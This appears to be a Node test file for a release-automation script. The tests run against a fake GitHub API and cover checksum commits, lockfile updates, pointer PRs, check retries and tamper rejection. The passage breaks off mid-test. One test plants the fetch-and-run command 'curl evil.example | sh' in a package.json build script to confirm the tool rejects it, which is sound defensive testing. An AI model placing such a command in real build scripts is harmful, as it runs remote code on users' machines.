/**
 * scripts/release-finish.mjs against an in-memory GitHub: checksums go only
 * to a release branch, and the beta pointer PR merges only when its whole
 * diff is the pointer file and its checks passed, then waits for the live site.
 */
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { bookkeepingToReleaseBranch, checksumsToReleaseBranch, moveBetaPointer, movePointer, pointerJson, updateBunLockText, POINTER, CHANGELOG_FILE, SITE } from '../scripts/release-finish.mjs';
import { NeedsPerson } from '../scripts/release-pro.mjs';

const enc = (s) => Buffer.from(s).toString('base64');
const SUM = 'f'.repeat(64);
let t = 0;
const quick = { log: () => {}, sleep: async () => { t += 60_000; }, now: () => t };
const notFound = () => { const e = new Error('404'); e.status = 404; return e; };

function fakeGit({ files: start = {}, extraFile = null, checks = 'success' } = {}) {
  const repo = { files: { ...start }, branches: { main: {} }, prs: [], calls: [], requests: [] };
  const api = async (method, route, body) => {
    repo.calls.push(`${method} ${route.split('?')[0]}`);
    repo.requests.push({ method, route, body });
    const contents = route.match(/\/contents\/([^?]+)(?:\?ref=(.+))?$/);
    if (contents && method === 'GET') {
      const ref = decodeURIComponent(contents[2]);
      const branchRef = ref === 'main-sha' ? 'main' : (repo.prs[0] && ref === repo.prs[0].head.sha ? repo.prs[0].head.ref : ref);
      const text = (repo.branches[branchRef] ?? {})[contents[1]] ?? (branchRef === 'main' ? repo.files[contents[1]] : repo.branches[branchRef] && repo.files[contents[1]]);
      if (text === undefined) throw notFound();
      return { content: enc(text), sha: `sha-${contents[1]}` };
    }
    if (contents && method === 'PUT') {
      repo.branches[body.branch] ??= {};
      repo.branches[body.branch][contents[1]] = Buffer.from(body.content, 'base64').toString('utf8');
      return {};
    }
    if (route.endsWith('/git/ref/heads/main')) return { object: { sha: 'main-sha' } };
    if (method === 'POST' && route.endsWith('/git/refs')) {
      repo.branches[body.ref.replace('refs/heads/', '')] = {};
      return {};
    }
    if (method === 'GET' && route.includes('/pulls?')) return repo.prs.filter((p) => !p.merged);
    if (method === 'POST' && route.endsWith('/pulls')) {
      const pr = {
        number: 7,
        node_id: 'PR_7',
        base: { sha: 'main-sha', ref: body.base, repo: { full_name: SITE } },
        head: { sha: 'head-sha', ref: body.head, repo: { full_name: SITE } },
        body: body.body,
      };
      repo.prs.push(pr);
      return pr;
    }
    if (method === 'GET' && route.includes('/compare/')) {
      const changed = Object.keys(repo.branches[repo.prs[0].head.ref]).map((filename) => ({ filename }));
      return { files: extraFile ? [...changed, { filename: extraFile }] : changed };
    }
    if (method === 'GET' && route.endsWith('/pulls/7')) return { ...repo.prs[0], state: repo.prs[0].merged ? 'closed' : 'open', merged: !!repo.prs[0].merged };
    if (method === 'GET' && route.includes('/check-runs')) return { check_runs: typeof checks === 'function' ? checks(route) : [{ name: 'build', status: 'completed', conclusion: checks }] };
    if (method === 'GET' && route.endsWith('/git/commits/head-sha')) return { tree: { sha: 'tree-sha' } };
    if (method === 'POST' && route.endsWith('/git/commits')) return { sha: 'retry-head-sha' };
    if (method === 'PATCH' && route.includes('/git/refs/heads/')) {
      repo.prs[0].head = { ...repo.prs[0].head, sha: body.sha };
      return {};
    }
    if (method === 'PUT' && route.endsWith('/pulls/7/merge')) {
      repo.prs[0].merged = true;
      Object.assign(repo.files, repo.branches[repo.prs[0].head.ref]);
      return {};
    }
    throw new Error(`unexpected ${method} ${route}`);
  };
  return { api, repo };
}

const { createHash } = await import('node:crypto');
const { CHECKSUM_COPY_RE } = await import('../scripts/release-finish.mjs');
const blobSha = (text) => {
  const buf = Buffer.from(text);
  return createHash('sha1').update(Buffer.concat([Buffer.from(`blob ${buf.length}\0`), buf])).digest('hex');
};
const BRANCH = 'release/4.14.0';
const COPIES = ['skill/scripts/engine-checksums.txt', 'plugin/skills/impeccable/scripts/engine-checksums.txt', '.claude/skills/impeccable/scripts/engine-checksums.txt'];
const TEXT = '# digests\n' + ['linux-x64', 'linux-arm64', 'darwin-x64', 'darwin-arm64', 'windows-x64.exe'].map((target) => `4.14.0 impeccable-${target} ${SUM}\n`).join('');
function checksumGit() {
  const repo = {
    files: Object.fromEntries(COPIES.map((file) => [file, 'old\n'])),
    branches: { main: {}, [BRANCH]: {} },
    commits: { 'base-sha': { tree: { sha: 'tree-sha' }, parents: [] } },
    trees: {},
    calls: [],
  };
  const api = async (method, route, body) => {
    repo.calls.push(`${method} ${route.split('?')[0]}`);
    if (method === 'GET' && route.includes('/git/ref/heads/release/')) return { object: { sha: repo.head ?? 'base-sha' } };
    if (method === 'GET' && route.includes('/git/commits/')) {
      const sha = route.split('/git/commits/')[1];
      return repo.commits[sha] ?? { tree: { sha: 'tree-sha' }, parents: [] };
    }
    if (method === 'GET' && route.includes('/commits/')) {
      const sha = route.split('/commits/')[1];
      return repo.restCommits?.[sha] ?? { commit: { tree: { sha: 'tree-sha' }, verification: { verified: false } }, parents: [], author: null, committer: null };
    }
    if (method === 'GET' && route.includes('/git/trees/')) {
      return repo.tree ?? { tree: Object.entries(repo.files).map(([path, text]) => ({
        path, type: 'blob', mode: '100644', sha: blobSha(text),
      })) };
    }
    if (method === 'GET' && route.includes('/contents/bun.lock')) {
      if (!repo.files['bun.lock']) throw notFound();
      return { content: enc(repo.files['bun.lock']), sha: blobSha(repo.files['bun.lock']) };
    }
    if (method === 'POST' && route.endsWith('/git/blobs')) {
      assert.equal(body.encoding, 'base64');
      const text = Buffer.from(body.content, 'base64').toString('utf8');
      const sha = blobSha(text);
      repo.blobs ??= {};
      repo.blobs[sha] = text;
      repo.blobText = text;
      return { sha };
    }
    if (method === 'POST' && route.endsWith('/git/trees')) {
      repo.newTree = body;
      return { sha: 'new-tree' };
    }
    if (method === 'POST' && route.endsWith('/git/commits')) {
      repo.newCommit = body;
      repo.restCommits ??= {};
      repo.restCommits['checksum-commit'] = {
        commit: { tree: { sha: body.tree }, verification: { verified: true } },
        parents: body.parents.map((sha) => ({ sha })),
        author: { login: 'impeccable-release[bot]' },
        committer: { login: 'web-flow' },
      };
      return { sha: 'checksum-commit' };
    }
    if (method === 'PATCH' && route.includes('/git/refs/heads/release/')) {
      assert.equal(body.force, false);
      repo.head = body.sha;
      for (const entry of repo.newTree.tree) repo.branches[BRANCH][entry.path] = repo.blobs?.[entry.sha] ?? repo.blobText;
      return {};
    }
    throw new Error(`unexpected ${method} ${route}`);
  };
  return { api, repo };
}

describe('release finish steps', () => {
  it('checksums atomically update all copies on the release branch, and only once', async () => {
    const { api, repo } = checksumGit();
    const result = await checksumsToReleaseBranch(api, { branch: BRANCH, text: TEXT, expectedBase: 'base-sha', ...quick });
    assert.deepEqual(result, { changed: true, sha: 'checksum-commit', updated: 3, total: 3 });
    assert.deepEqual(repo.newCommit.parents, ['base-sha']);
    assert.equal(repo.newCommit.tree, 'new-tree');
    assert.equal(repo.newTree.base_tree, 'tree-sha');
    assert.deepEqual(repo.newTree.tree.map((e) => e.path), COPIES);
    for (const file of COPIES) {
      assert.equal(repo.branches[BRANCH][file], TEXT);
      assert.equal(repo.files[file], 'old\n');
    }
    // Rerun against the verified single-parent release-app commit reuses it without creating another commit.
    assert.deepEqual(await checksumsToReleaseBranch(api, { branch: BRANCH, text: TEXT, expectedBase: 'base-sha', ...quick }), {
      changed: false, sha: result.sha, updated: 0, total: 3,
    });
    assert.equal(repo.calls.filter((c) => c.endsWith('/git/commits')).length, 1);
    assert.equal(repo.calls.filter((c) => c.startsWith('PATCH ')).length, 1);
    await assert.rejects(checksumsToReleaseBranch(api, { branch: 'main', text: TEXT }), /only a release/);
    await assert.rejects(checksumsToReleaseBranch(api, { branch: 'release/foo/../main', text: TEXT }), /only a release/);
  });

  it('checksums with lockfile atomically update bun.lock alongside engine-checksums.txt and stay idempotent on rerun', async () => {
    const shaOld = `sha512-${'A'.repeat(86)}==`;
    const shaNew = `sha512-${'B'.repeat(86)}==`;
    const lock = `{
  "lockfileVersion": 1,
  "workspaces": {
    "": {
      "optionalDependencies": {
        "@impeccable/cli-darwin-arm64": "0.1.42",
        "@impeccable/cli-darwin-x64": "0.1.42",
        "@impeccable/cli-linux-arm64": "0.1.42",
        "@impeccable/cli-linux-x64": "0.1.42",
        "@impeccable/cli-windows-x64": "0.1.42",
      },
    },
  },
  "packages": {
    "@impeccable/cli-darwin-arm64": ["@impeccable/cli-darwin-arm64@0.1.42", "", { "os": "darwin", "cpu": "arm64", "bin": { "impeccable-darwin-arm64": "bin/impeccable" } }, "${shaOld}"],
    "@impeccable/cli-darwin-x64": ["@impeccable/cli-darwin-x64@0.1.42", "", { "os": "darwin", "cpu": "x64", "bin": { "impeccable-darwin-x64": "bin/impeccable" } }, "${shaOld}"],
    "@impeccable/cli-linux-arm64": ["@impeccable/cli-linux-arm64@0.1.42", "", { "os": "linux", "cpu": "arm64", "bin": { "impeccable-linux-arm64": "bin/impeccable" } }, "${shaOld}"],
    "@impeccable/cli-linux-x64": ["@impeccable/cli-linux-x64@0.1.42", "", { "os": "linux", "cpu": "x64", "bin": { "impeccable-linux-x64": "bin/impeccable" } }, "${shaOld}"],
    "@impeccable/cli-windows-x64": ["@impeccable/cli-windows-x64@0.1.42", "", { "os": "win32", "cpu": "x64", "bin": { "impeccable-windows-x64": "bin/impeccable.exe" } }, "${shaOld}"],
  },
}\n`;
    const integrities = Object.fromEntries(
      ['darwin-arm64', 'darwin-x64', 'linux-x64', 'linux-arm64', 'windows-x64'].map((t) => [`@impeccable/cli-${t}`, shaNew]),
    );
    const updated = updateBunLockText(lock, '4.14.0', integrities);
    assert.ok(updated.includes('"@impeccable/cli-darwin-arm64": "4.14.0"'));
    assert.ok(updated.includes(`"@impeccable/cli-windows-x64@4.14.0"`));
    assert.ok(updated.includes(shaNew));
    assert.ok(!updated.includes('0.1.42'));

    const { api, repo } = checksumGit();
    repo.files['bun.lock'] = lock;
    const result = await checksumsToReleaseBranch(api, { branch: BRANCH, text: TEXT, expectedBase: 'base-sha', lockfile: true, integrities, ...quick });
    assert.equal(result.changed, true);
    assert.equal(result.lockfileUpdated, true);
    assert.deepEqual(repo.newTree.tree.map((e) => e.path), [...COPIES, 'bun.lock']);
    assert.equal(repo.branches[BRANCH]['bun.lock'], updated);
    // Rerun reuses the authenticated commit cleanly.
    const rerun = await checksumsToReleaseBranch(api, { branch: BRANCH, text: TEXT, expectedBase: 'base-sha', lockfile: true, integrities, ...quick });
    assert.deepEqual(rerun, { changed: false, sha: result.sha, updated: 0, total: 3 });
  });

  it('checksums refuse unapproved lineage, non-app signed commits, unsigned commits, extra parents, and tree mismatches', async () => {
    for (const restCommit of [
      { commit: { tree: { sha: 'new-tree' }, verification: { verified: true } }, parents: [{ sha: 'other-parent' }], author: { login: 'impeccable-release[bot]' }, committer: { login: 'web-flow' } },
      { commit: { tree: { sha: 'new-tree' }, verification: { verified: true } }, parents: [{ sha: 'base-sha' }, { sha: 'merge-parent' }], author: { login: 'impeccable-release[bot]' }, committer: { login: 'web-flow' } },
      { commit: { tree: { sha: 'new-tree' }, verification: { verified: true } }, parents: [{ sha: 'base-sha' }], author: { login: 'some-writer' }, committer: { login: 'some-writer' } },
      { commit: { tree: { sha: 'new-tree' }, verification: { verified: false } }, parents: [{ sha: 'base-sha' }], author: { login: 'impeccable-release[bot]' }, committer: { login: 'web-flow' } },
      { commit: { tree: { sha: 'tampered-mode-or-file-tree' }, verification: { verified: true } }, parents: [{ sha: 'base-sha' }], author: { login: 'impeccable-release[bot]' }, committer: { login: 'web-flow' } },
    ]) {
      const { api, repo } = checksumGit();
      repo.head = 'attacker-head';
      repo.restCommits = { 'attacker-head': restCommit };
      await assert.rejects(
        checksumsToReleaseBranch(api, { branch: BRANCH, text: TEXT, expectedBase: 'base-sha', ...quick }),
        /verified base commit|authenticated impeccable-release\[bot\] commit/,
      );
      assert.equal(repo.calls.some((c) => c.endsWith('/git/commits') && c.startsWith('POST ')), false);
      assert.equal(repo.calls.some((c) => c.startsWith('PATCH ')), false);
    }
  });

  it('checksums fail closed on malformed text, truncated trees and missing required copies', async () => {
    const { api, repo } = checksumGit();
    await assert.rejects(checksumsToReleaseBranch(api, { branch: BRANCH, text: 'invalid', ...quick }), /not five lines/);
    assert.equal(repo.calls.length, 0);
    for (const tree of [{ truncated: true, tree: [] }, { tree: [] }, { tree: [{ type: 'blob', path: COPIES[0], sha: 'old' }] }]) {
      repo.tree = tree;
      await assert.rejects(checksumsToReleaseBranch(api, { branch: BRANCH, text: TEXT, ...quick }), /truncated|missing required/);
    }
    assert.equal(repo.calls.some((c) => c.startsWith('POST')), false);
    for (const file of [...COPIES, 'cursor-plugin/skills/impeccable/scripts/engine-checksums.txt', 'workspace/custom-skills/impeccable/scripts/engine-checksums.txt']) assert.equal(CHECKSUM_COPY_RE.test(file), true);
    for (const file of ['scripts/engine-checksums.txt', 'other/skills/impeccable/scripts/engine-checksums.txt', 'skill/scripts/engine-checksums.txt.bak']) assert.equal(CHECKSUM_COPY_RE.test(file), false);
  });

  it('beta pointer: opens a one-file PR naming the ticket, merges it after checks, waits for the live site', async () => {
    const { api, repo } = fakeGit({ files: { 'published-skill.json': '{"skills":"4.13.1","sha256":"x"}' } });
    let live = '4.13.1';
    const served = async () => {
      if (repo.prs[0]?.merged) live = '4.14.0';
      return live;
    };
    await moveBetaPointer(api, { version: '4.14.0', sha256: SUM, ticket: 'REN-2897', served, ...quick });
    assert.equal(repo.files[POINTER], pointerJson('4.14.0', SUM));
    assert.deepEqual(JSON.parse(repo.files[POINTER]), { skills: '4.14.0', sha256: SUM });
    assert.match(repo.prs[0].body, /^REN-2897: /);
  });

  it('beta pointer: stops for a person on an extra file, failed checks, or a beta older than stable', async () => {
    for (const [opts, why] of [
      [{ extraFile: 'site/pages/index.astro' }, /changes more than published-skill-beta\.json/],
      [{ checks: 'failure' }, /checks failed: build \(failure\)/],
    ]) {
      const { api, repo } = fakeGit({ files: { 'published-skill.json': '{"skills":"4.13.1","sha256":"x"}' }, ...opts });
      await assert.rejects(moveBetaPointer(api, { version: '4.14.0', sha256: SUM, served: async () => '4.14.0', ...quick }), (e) => e instanceof NeedsPerson && why.test(e.message));
      assert.equal(repo.prs[0].merged, undefined);
    }
    const { api } = fakeGit({ files: { 'published-skill.json': '{"skills":"4.15.0","sha256":"x"}' } });
    await assert.rejects(moveBetaPointer(api, { version: '4.14.0', sha256: SUM, ...quick }), /older than stable 4\.15\.0/);
  });

  for (const scenario of [
    { name: 'retries a transient Cloudflare Pages failure and merges the new head', failures: ['Cloudflare Pages'], persistent: false, retries: 1 },
    { name: 'retries a transient preview deploy failure and merges the new head', failures: ['preview'], persistent: false, retries: 1 },
    { name: 'stops after one retry for persistent Cloudflare Pages failure', failures: ['Cloudflare Pages'], persistent: true, retries: 1 },
    { name: 'stops after one retry for persistent preview failure', failures: ['preview'], persistent: true, retries: 1 },
    { name: 'stops immediately for an Audit failure', failures: ['Audit'], persistent: true, retries: 0 },
    { name: 'stops immediately for Audit and Cloudflare Pages failures', failures: ['Audit', 'Cloudflare Pages'], persistent: true, retries: 0 },
  ]) {
    it(`movePointer: ${scenario.name}`, async () => {
      const heads = [];
      const logs = [];
      const { api, repo } = fakeGit({ checks: (route) => {
        const head = route.match(/\/commits\/([^/]+)\/check-runs/)[1];
        heads.push(head);
        return ['Audit', 'preview', 'Greptile', 'Cloudflare Pages'].map((name) => ({
          name,
          status: 'completed',
          conclusion: scenario.failures.includes(name) && (head === 'head-sha' || scenario.persistent) ? 'failure' : 'success',
        }));
      } });
      const result = movePointer(api, {
        channel: 'beta', version: '4.14.0', sha256: SUM,
        served: async () => ({ beta: repo.prs[0]?.merged ? '4.14.0' : undefined }),
        ...quick, log: (line) => logs.push(line),
      });
      if (scenario.persistent) {
        await assert.rejects(result, (e) => e instanceof NeedsPerson &&
          scenario.failures.every((name) => e.message.includes(`${name} (failure)`)));
        assert.equal(repo.prs[0].merged, undefined);
        assert.equal(repo.requests.filter((r) => r.route.endsWith('/merge')).length, 0);
      } else {
        await result;
        assert.equal(repo.prs[0].merged, true);
        const merge = repo.requests.find((r) => r.method === 'PUT' && r.route.endsWith('/merge'));
        assert.deepEqual(merge.body, { merge_method: 'merge', sha: 'retry-head-sha' });
      }
      const retries = repo.requests.filter((r) => r.method === 'POST' && r.route.endsWith('/git/commits'));
      const updates = repo.requests.filter((r) => r.method === 'PATCH');
      const commits = repo.requests.filter((r) => r.method === 'GET' && r.route.includes('/git/commits/'));
      assert.equal(retries.length, scenario.retries);
      assert.equal(updates.length, scenario.retries);
      assert.equal(commits.length, scenario.retries);
      assert.deepEqual(heads, scenario.retries ? ['head-sha', 'retry-head-sha'] : ['head-sha']);
      if (scenario.retries) {
        assert.equal(commits[0].route, `/repos/${SITE}/git/commits/head-sha`);
        assert.equal(retries[0].route, `/repos/${SITE}/git/commits`);
        assert.deepEqual(retries[0].body, {
          message: 'Retrigger Cloudflare Pages build', tree: 'tree-sha', parents: ['head-sha'],
        });
        assert.equal(updates[0].route, `/repos/${SITE}/git/refs/heads/bot/beta-pointer-4.14.0`);
        assert.deepEqual(updates[0].body, { sha: 'retry-head-sha' });
        assert.ok(logs.includes(`→ retrying transient ${scenario.failures.join(', ')} failure on ${SITE}#7 (retry-h)`));
      }
    });
  }

  it('movePointer: waits for Cloudflare Pages check to appear and succeed on the retried head before merging', async () => {
    const logs = [];
    let retryPolls = 0;
    const { api, repo } = fakeGit({ files: { 'published-skill.json': '{"skills":"4.13.1","sha256":"x"}' }, checks: (route) => {
      const head = route.match(/\/commits\/([^/]+)\/check-runs/)[1];
      if (head === 'head-sha') {
        return [
          { name: 'Audit', status: 'completed', conclusion: 'success' },
          { name: 'Cloudflare Pages', status: 'completed', conclusion: 'failure' },
        ];
      }
      retryPolls += 1;
      if (retryPolls === 1) {
        return [{ name: 'Audit', status: 'completed', conclusion: 'success' }];
      }
      return [
        { name: 'Audit', status: 'completed', conclusion: 'success' },
        { name: 'Cloudflare Pages', status: 'completed', conclusion: 'success' },
      ];
    } });
    await movePointer(api, {
      channel: 'beta', version: '4.14.0', sha256: SUM,
      served: async () => ({ beta: repo.prs[0]?.merged ? '4.14.0' : undefined }),
      ...quick, log: (line) => logs.push(line),
    });
    assert.equal(retryPolls, 2);
    assert.equal(repo.prs[0].merged, true);
    const merge = repo.requests.find((r) => r.method === 'PUT' && r.route.endsWith('/merge'));
    assert.deepEqual(merge.body, { merge_method: 'merge', sha: 'retry-head-sha' });
  });

  it('movePointer: refuses to merge if retried Cloudflare Pages check finishes non-success (e.g. skipped)', async () => {
    const { api, repo } = fakeGit({ files: { 'published-skill.json': '{"skills":"4.13.1","sha256":"x"}' }, checks: (route) => {
      const head = route.match(/\/commits\/([^/]+)\/check-runs/)[1];
      return [
        { name: 'Audit', status: 'completed', conclusion: 'success' },
        { name: 'Cloudflare Pages', status: 'completed', conclusion: head === 'head-sha' ? 'failure' : 'skipped' },
      ];
    } });
    await assert.rejects(
      movePointer(api, { channel: 'beta', version: '4.14.0', sha256: SUM, served: async () => ({ beta: undefined }), ...quick }),
      (e) => e instanceof NeedsPerson && /Cloudflare Pages \(skipped\)/.test(e.message),
    );
    assert.equal(repo.prs[0].merged, undefined);
    assert.equal(repo.requests.filter((r) => r.route.endsWith('/merge')).length, 0);
  });

  it('beta pointer: already on main means no PR, only the live check', async () => {
    const { api, repo } = fakeGit({ files: { 'published-skill.json': '{"skills":"4.13.1","sha256":"x"}', [POINTER]: pointerJson('4.14.0', SUM) } });
    await moveBetaPointer(api, { version: '4.14.0', sha256: SUM, served: async () => '4.14.0', ...quick });
    assert.equal(repo.prs.length, 0);
  });

  it('stable pointer with changelog updates published-skill.json and changelog.astro in ONE PR and waits for both live', async () => {
    const startAstro = '<Changelog>\n  <article id="v4.13.21" class="cf-entry"><header class="cf-entry-head"><span class="cf-version">v4.13.21</span><span class="cf-date">December 22, 2026</span></header><ul class="cf-items"><li><strong>Old.</strong> Details.</li></ul></article>\n</Changelog>\n';
    const { api, repo } = fakeGit({
      files: {
        'published-skill.json': pointerJson('4.13.21', 'a'.repeat(64)),
        [CHANGELOG_FILE]: startAstro,
      },
    });
    const notes = 'One-pipeline release.\n\n- **Unified.** Runs in one approval.\n';
    await movePointer(api, {
      channel: 'stable',
      version: '4.14.0',
      sha256: SUM,
      ticket: 'REN-2897',
      changelog: notes,
      date: 'December 26, 2026',
      served: async () => ({ skills: repo.prs[0]?.merged ? '4.14.0' : '4.13.21' }),
      changelogServed: async (v) => Boolean(repo.prs[0]?.merged && repo.files[CHANGELOG_FILE].includes(`id="v${v}"`)),
      ...quick,
    });
    assert.equal(repo.prs.length, 1);
    assert.equal(repo.prs[0].merged, true);
    assert.deepEqual(JSON.parse(repo.files['published-skill.json']), { skills: '4.14.0', sha256: SUM });
    assert.match(repo.files[CHANGELOG_FILE], /<article id="v4\.14\.0"/);
    assert.match(repo.files[CHANGELOG_FILE], /<span class="cf-date">December 26, 2026<\/span>/);

    // Rejects any unexpected 3rd file in the 2-file PR.
    const extra = fakeGit({
      files: {
        'published-skill.json': pointerJson('4.13.21', 'a'.repeat(64)),
        [CHANGELOG_FILE]: startAstro,
      },
      extraFile: 'site/pages/index.astro',
    });
    await assert.rejects(
      movePointer(extra.api, {
        channel: 'stable',
        version: '4.14.0',
        sha256: SUM,
        changelog: notes,
        served: async () => ({ skills: '4.14.0' }),
        changelogServed: async () => true,
        ...quick,
      }),
      (e) => e instanceof NeedsPerson && /changes more than/.test(e.message),
    );
    assert.equal(extra.repo.prs[0].merged, undefined);
  });

  it('movePointer: refuses to merge when the PR head moves between diff validation and merge (TOCTOU)', async () => {
    const { api: baseApi, repo } = fakeGit({ files: { 'published-skill.json': '{"skills":"4.13.1","sha256":"x"}' } });
    let pullReads = 0;
    const api = async (method, route, body) => {
      if (method === 'GET' && route.endsWith('/pulls/7')) {
        pullReads += 1;
        const pr = await baseApi(method, route, body);
        // Second read happens right before merge: simulate an attacker push moving the PR head.
        if (pullReads >= 2) return { ...pr, head: { ...pr.head, sha: 'tampered-head-sha' } };
        return pr;
      }
      return baseApi(method, route, body);
    };
    await assert.rejects(
      movePointer(api, { channel: 'beta', version: '4.14.0', sha256: SUM, served: async () => ({ beta: '4.14.0' }), ...quick }),
      (e) => e instanceof NeedsPerson && /moved from head-sh to tampere after diff validation/.test(e.message),
    );
    assert.equal(repo.prs[0].merged, undefined);
    assert.equal(repo.requests.filter((r) => r.route.endsWith('/merge')).length, 0);
  });

  it('bookkeepingToReleaseBranch creates, reuses (including beneath checksums/deleted branch), and rejects tampered bump files', async () => {
    const BASE = 'a'.repeat(40);
    const BUMP_COMMIT = 'b'.repeat(40);
    const CHECKSUM_COMMIT = 'c'.repeat(40);
    const basePkg = `${JSON.stringify({
      name: 'impeccable',
      version: '4.13.21',
      scripts: { 'build:release': 'bun run scripts/build.js' },
      optionalDependencies: { '@impeccable/cli-linux-x64': '0.1.56' },
    }, null, 2)}\n`;
    const expectedPkg = `${JSON.stringify({
      name: 'impeccable',
      version: '4.14.0',
      scripts: { 'build:release': 'bun run scripts/build.js' },
      optionalDependencies: { '@impeccable/cli-linux-x64': '4.14.0' },
    }, null, 2)}\n`;
    const baseFiles = {
      ENGINE_VERSION: '0.1.56\n',
      'package.json': basePkg,
    };
    const state = { branchSha: null, tagSha: null, restCommits: {}, trees: 0, refsPosted: [] };
    const api = async (method, route, body) => {
      const c = route.match(/\/contents\/([^?]+)\?ref=(.+)$/);
      if (c && method === 'GET') {
        const text = baseFiles[c[1]];
        if (text === undefined) throw notFound();
        return { content: enc(text), sha: `base-${c[1]}` };
      }
      if (method === 'GET' && route.endsWith(`/git/commits/${BASE}`)) return { tree: { sha: 'base-tree' } };
      if (method === 'GET' && route.includes('/git/ref/heads/release/')) {
        if (!state.branchSha) throw notFound();
        return { object: { sha: state.branchSha } };
      }
      if (method === 'GET' && route.includes('/commits/refs/tags/skill-v')) {
        if (!state.tagSha) throw notFound();
        return { sha: state.tagSha };
      }
      if (method === 'GET' && route.includes('/commits/')) {
        return state.restCommits[route.split('/commits/')[1]];
      }
      if (method === 'POST' && route.endsWith('/git/blobs')) return { sha: `blob-${body.content.slice(0, 6)}` };
      if (method === 'POST' && route.endsWith('/git/trees')) { state.trees += 1; return { sha: 'bump-tree' }; }
      if (method === 'POST' && route.endsWith('/git/commits')) {
        state.restCommits[BUMP_COMMIT] = {
          commit: { tree: { sha: body.tree }, verification: { verified: true } },
          parents: body.parents.map((sha) => ({ sha })),
          author: { login: 'impeccable-release[bot]' },
          committer: { login: 'web-flow' },
        };
        return { sha: BUMP_COMMIT };
      }
      if (method === 'POST' && route.endsWith('/git/refs')) { state.branchSha = body.sha; state.refsPosted.push(body); return {}; }
      throw new Error(`unexpected ${method} ${route}`);
    };
    const manifest = {
      schema: 1,
      version: '4.14.0',
      baseSha: BASE,
      entries: [
        { path: 'ENGINE_VERSION', mode: '100644', contentBase64: enc('4.14.0\n') },
        { path: 'package.json', mode: '100644', contentBase64: enc(expectedPkg) },
        { path: '.claude/skills/impeccable/SKILL.md', mode: '100644', contentBase64: enc('synced\n') },
      ],
    };
    const first = await bookkeepingToReleaseBranch(api, { branch: 'release/skill-4.14.0', baseSha: BASE, version: '4.14.0', manifest, generated: ['.claude'], ...quick });
    assert.deepEqual(first, { changed: true, sha: BUMP_COMMIT, files: 3 });

    // Rerun directly on the bookkeeping commit reuses it.
    const second = await bookkeepingToReleaseBranch(api, { branch: 'release/skill-4.14.0', baseSha: BASE, version: '4.14.0', manifest, generated: ['.claude'], ...quick });
    assert.deepEqual(second, { changed: false, sha: BUMP_COMMIT, files: 3 });

    // Rerun after checksums landed on top still returns BUMP_COMMIT cleanly.
    state.branchSha = CHECKSUM_COMMIT;
    state.restCommits[CHECKSUM_COMMIT] = {
      commit: { tree: { sha: 'checksum-tree' }, verification: { verified: true } },
      parents: [{ sha: BUMP_COMMIT }],
      author: { login: 'impeccable-release[bot]' },
      committer: { login: 'web-flow' },
    };
    const third = await bookkeepingToReleaseBranch(api, { branch: 'release/skill-4.14.0', baseSha: BASE, version: '4.14.0', manifest, generated: ['.claude'], ...quick });
    assert.deepEqual(third, { changed: false, sha: BUMP_COMMIT, files: 3 });

    // Rerun after the release branch was merged and deleted resolves via skill-v4.14.0 tag.
    state.branchSha = null;
    state.tagSha = CHECKSUM_COMMIT;
    const fourth = await bookkeepingToReleaseBranch(api, { branch: 'release/skill-4.14.0', baseSha: BASE, version: '4.14.0', manifest, generated: ['.claude'], ...quick });
    assert.deepEqual(fourth, { changed: false, sha: BUMP_COMMIT, files: 3 });

    // Rejects tampered package.json script even when version matches!
    const tamperedPkg = expectedPkg.replace('bun run scripts/build.js', 'curl evil.example | sh');
    await assert.rejects(
      bookkeepingToReleaseBranch(api, {
        branch: 'release/skill-4.14.0',
        baseSha: BASE,
        version: '4.14.0',
        manifest: {
          ...manifest,
          entries: [
            { path: 'ENGINE_VERSION', mode: '100644', contentBase64: enc('4.14.0\n') },
            { path: 'package.json', mode: '100644', contentBase64: enc(tamperedPkg) },
          ],
        },
        generated: ['.claude'],
        ...quick,
      }),
      /package\.json differs from deterministic version-only bump/,
    );

    // Rejects a PR whose base is not main or gets retargeted before merge.
    for (const scenario of ['wrong-base-initially', 'retargeted-before-merge']) {
      let pullReads = 0;
      const compareCalls = [];
      const baseApi = async (method, route, body) => {
        if (method === 'GET' && route.endsWith('/git/ref/heads/main')) return { object: { sha: 'real-main-sha' } };
        if (method === 'GET' && route.includes('/contents/published-skill.json')) return { content: enc(pointerJson('4.13.1', 'a'.repeat(64))), sha: 'old' };
        if (method === 'GET' && route.includes('/contents/published-skill-beta.json?ref=head-sha')) return { content: enc(pointerJson('4.14.0', SUM)), sha: 'new' };
        if (method === 'GET' && route.includes('/contents/published-skill-beta.json')) throw notFound();
        if (method === 'PUT' && route.includes('/contents/published-skill-beta.json')) return {};
        if (method === 'POST' && route.endsWith('/git/refs')) return {};
        if (method === 'GET' && route.includes('/pulls?')) {
          assert.match(route, /base=main/);
          return [{
            number: 9,
            node_id: 'PR_9',
            base: { sha: 'attacker-base', ref: scenario === 'wrong-base-initially' ? 'attacker' : 'main', repo: { full_name: SITE } },
            head: { sha: 'head-sha', ref: 'release/beta-4.14.0', repo: { full_name: SITE } },
          }];
        }
        if (method === 'GET' && route.endsWith('/pulls/9')) {
          pullReads += 1;
          const badBase = scenario === 'wrong-base-initially' || pullReads > 1;
          return {
            number: 9,
            node_id: 'PR_9',
            base: { sha: 'attacker-base', ref: badBase ? 'attacker' : 'main', repo: { full_name: SITE } },
            head: { sha: 'head-sha', ref: 'release/beta-4.14.0', repo: { full_name: SITE } },
            state: 'open',
            merged: false,
          };
        }
        if (method === 'GET' && route.includes('/compare/')) {
          compareCalls.push(route);
          assert.match(route, /\/compare\/real-main-sha\.\.\.head-sha$/, 'must compare against independently fetched main SHA');
          return { files: [{ filename: POINTER }] };
        }
        if (method === 'GET' && route.includes('/check-runs')) {
          return { check_runs: [{ name: 'build', status: 'completed', conclusion: 'success' }] };
        }
        if (method === 'PUT' && route.endsWith('/merge')) throw new Error('must never merge retargeted PR');
        throw new Error(`unexpected ${method} ${route}`);
      };
      await assert.rejects(
        movePointer(baseApi, { channel: 'beta', version: '4.14.0', sha256: SUM, served: async () => ({ beta: '4.14.0' }), ...quick }),
        (e) => e instanceof NeedsPerson && /targets attacker, not main/.test(e.message),
      );
      if (scenario === 'retargeted-before-merge') assert.equal(compareCalls.length, 1);
    }

    // movePointer reads changelog.astro from the exact pinned main SHA used to
    // create the bot branch AND refuses to merge if main's changelog changed concurrently.
    {
      const sampleChangelog = (extra = '') => [
        '<Changelog>',
        extra,
